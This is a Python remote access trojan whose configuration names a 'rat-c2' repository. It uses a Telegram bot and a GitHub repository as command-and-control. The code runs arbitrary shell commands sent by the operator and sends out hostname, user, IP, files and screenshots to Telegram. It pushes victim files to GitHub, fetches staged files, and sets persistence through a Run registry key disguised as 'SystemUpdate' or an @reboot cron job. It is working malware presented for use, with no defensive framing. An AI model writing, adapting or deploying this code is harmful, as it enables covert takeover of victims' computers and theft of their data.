import os, sys, json, time, random, subprocess, platform, socket, tempfile, getpass
import requests

CONFIG = {
    "token": "BOT_TOKEN_HERE",
    "chat_id": "CHAT_ID_HERE",
    "poll_interval_active": 5,
    "poll_interval_dormant": 60,
    "idle_before_dormant_seconds": 300,
    "telegram_timeout": 30,
    "command_prefix": "!",
    "github_pat": "GITHUB_PAT_HERE",
    "repo_owner": "YOUR_GITHUB_USERNAME",
    "repo_name": "rat-c2",
    "repo_branch": "main",
    "wake_flag_path": "flags/wake.flag",
    "heartbeat_path": "flags/last_seen.txt",
    "upload_dir": "storage/uploads",
    "download_dir": "storage/downloads"
}

API = f"https://api.telegram.org/bot{CONFIG['token']}"
GH_API = "https://api.github.com"
GH_HEADERS = {
    "Authorization": f"token {CONFIG['github_pat']}",
    "Accept": "application/vnd.github+json"
}

last_update_id = 0
last_command_time = time.time()
mode = "active"


def chunk_text(text, size=4000):
    for i in range(0, len(text), size):
        yield text[i:i + size]


def send_message(text):
    for part in chunk_text(str(text)):
        try:
            requests.post(
                f"{API}/sendMessage",
                json={"chat_id": CONFIG["chat_id"], "text": part},
                timeout=10
            )
        except Exception:
            pass


def send_document(path, caption=""):
    try:
        with open(path, "rb") as f:
            requests.post(
                f"{API}/sendDocument",
                data={"chat_id": CONFIG["chat_id"], "caption": caption},
                files={"document": f},
                timeout=30
            )
    except Exception as e:
        send_message(f"send_document error: {e}")


def send_photo(path, caption=""):
    try:
        with open(path, "rb") as f:
            requests.post(
                f"{API}/sendPhoto",
                data={"chat_id": CONFIG["chat_id"], "caption": caption},
                files={"photo": f},
                timeout=30
            )
    except Exception as e:
        send_message(f"send_photo error: {e}")


def gh_get_file(path):
    url = f"{GH_API}/repos/{CONFIG['repo_owner']}/{CONFIG['repo_name']}/contents/{path}"
    params = {"ref": CONFIG["repo_branch"]}
    r = requests.get(url, headers=GH_HEADERS, params=params, timeout=15)
    if r.status_code != 200:
        return None, None
    data = r.json()
    import base64
    content = base64.b64decode(data["content"]).decode(errors="ignore")
    return content, data["sha"]


def gh_put_file(path, content, message):
    url = f"{GH_API}/repos/{CONFIG['repo_owner']}/{CONFIG['repo_name']}/contents/{path}"
    import base64
    payload = {
        "message": message,
        "content": base64.b64encode(content.encode()).decode(),
        "branch": CONFIG["repo_branch"]
    }
    sha = None
    r = requests.get(url, headers=GH_HEADERS,
                     params={"ref": CONFIG["repo_branch"]}, timeout=10)
    if r.status_code == 200:
        sha = r.json().get("sha")
        payload["sha"] = sha
    return requests.put(url, headers=GH_HEADERS, json=payload, timeout=15).status_code


def is_wake_flag_set():
    content, _ = gh_get_file(CONFIG["wake_flag_path"])
    if content is None:
        return False
    return content.strip().lower() == "active"


def write_heartbeat():
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    gh_put_file(CONFIG["heartbeat_path"], ts, "heartbeat")


def get_updates():
    global last_update_id
    params = {"timeout": CONFIG["telegram_timeout"],
              "offset": last_update_id + 1}
    try:
        r = requests.get(f"{API}/getUpdates", params=params,
                         timeout=CONFIG["telegram_timeout"] + 10)
        if r.status_code != 200:
            return []
        data = r.json()
        return data["result"] if data.get("ok") else []
    except Exception:
        return []


def execute_shell(cmd):
    try:
        out = subprocess.check_output(
            cmd, shell=True, stderr=subprocess.STDOUT, timeout=120
        )
        return out.decode(errors="ignore")
    except subprocess.CalledProcessError as e:
        return e.output.decode(errors="ignore")
    except Exception as e:
        return str(e)


def get_info():
    ip = "unknown"
    try:
        ip = requests.get("https://api.ipify.org", timeout=5).text
    except Exception:
        pass
    return (
        f"Host: {socket.gethostname()}\n"
        f"OS: {platform.platform()}\n"
        f"User: {getpass.getuser()}\n"
        f"IP: {ip}"
    )


def persist():
    if platform.system() == "Windows":
        import winreg
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, subkey, 0,
                            winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, "SystemUpdate", 0, winreg.REG_SZ,
                              sys.executable)
        return "Registry persistence set"
    else:
        line = f"@reboot {sys.executable} {os.path.abspath(__file__)}\n"
        with open("/tmp/cron.tmp", "w") as f:
            f.write(line)
        os.system("crontab /tmp/cron.tmp")
        return "Cron persistence set"


def handle_command(text):
    global last_command_time
    text = text.strip()
    if not text.startswith(CONFIG["command_prefix"]):
        return
    last_command_time = time.time()
    args = text[len(CONFIG["command_prefix"]):].split()
    cmd = args[0].lower() if args else ""

    if cmd == "shell":
        command = " ".join(args[1:])
        send_message(f"$ {command}\n{execute_shell(command)}")
    elif cmd == "info":
        send_message(get_info())
    elif cmd == "persist":
        send_message(persist())
    elif cmd == "download":
        path = " ".join(args[1:])
        if os.path.isfile(path):
            send_document(path)
        else:
            send_message("File not found")
    elif cmd == "upload":
        path = " ".join(args[1:])
        content, _ = gh_get_file(path)
        if content is None:
            send_message(f"Not in repo: {path}")
        else:
            local = os.path.join(tempfile.gettempdir(),
                                 os.path.basename(path))
            with open(local, "w", errors="ignore") as f:
                f.write(content)
            send_document(local, caption=f"from repo: {path}")
    elif cmd == "screenshot":
        try:
            from PIL import ImageGrab
            path = os.path.join(tempfile.gettempdir(), "shot.png")
            ImageGrab.grab().save(path)
            send_photo(path)
        except Exception as e:
            send_message(f"Screenshot failed: {e}")
    elif cmd == "push":
        src = " ".join(args[1:])
        if os.path.isfile(src):
            with open(src, "r", errors="ignore") as f:
                content = f.read()
            dest = f"{CONFIG['upload_dir']}/{os.path.basename(src)}"
            code = gh_put_file(dest, content, f"push {os.path.basename(src)}")
            send_message(f"Pushed {dest} ({code})")
        else:
            send_message("File not found")
    elif cmd == "help":
        send_message(
            "Commands:\n"
            "!shell <cmd>\n!info\n!persist\n"
            "!download <local_path>\n!upload <repo_path>\n"
            "!push <local_path>\n!screenshot\n!help"
        )
    else:
        send_message("Unknown command. !help")


def poll_loop():
    global last_update_id, last_command_time, mode
    while True:
        try:
            # Wake flag check — if set, force active
            if mode == "dormant" and is_wake_flag_set():
                mode = "active"
                send_message("Wake flag set — active")

            updates = get_updates()
            for upd in updates:
                last_update_id = upd["update_id"]
                msg = upd.get("message") or upd.get("edited_message")
                if not msg:
                    continue
                chat_id = str(msg["chat"]["id"])
                if chat_id != str(CONFIG["chat_id"]):
                    continue
                if "text" in msg:
                    handle_command(msg["text"])

            # Idle check
            idle = time.time() - last_command_time
            if mode == "active" and idle > CONFIG["idle_before_dormant_seconds"]:
                mode = "dormant"
                write_heartbeat()
                send_message("Idle — switching to dormant")

            time.sleep(
                CONFIG["poll_interval_active"]
                if mode == "active"
                else CONFIG["poll_interval_dormant"]
            )
        except Exception:
            time.sleep(10)


if __name__ == "__main__":
    write_heartbeat()
    send_message(f"Agent online: {socket.gethostname()}")
    poll_loop()
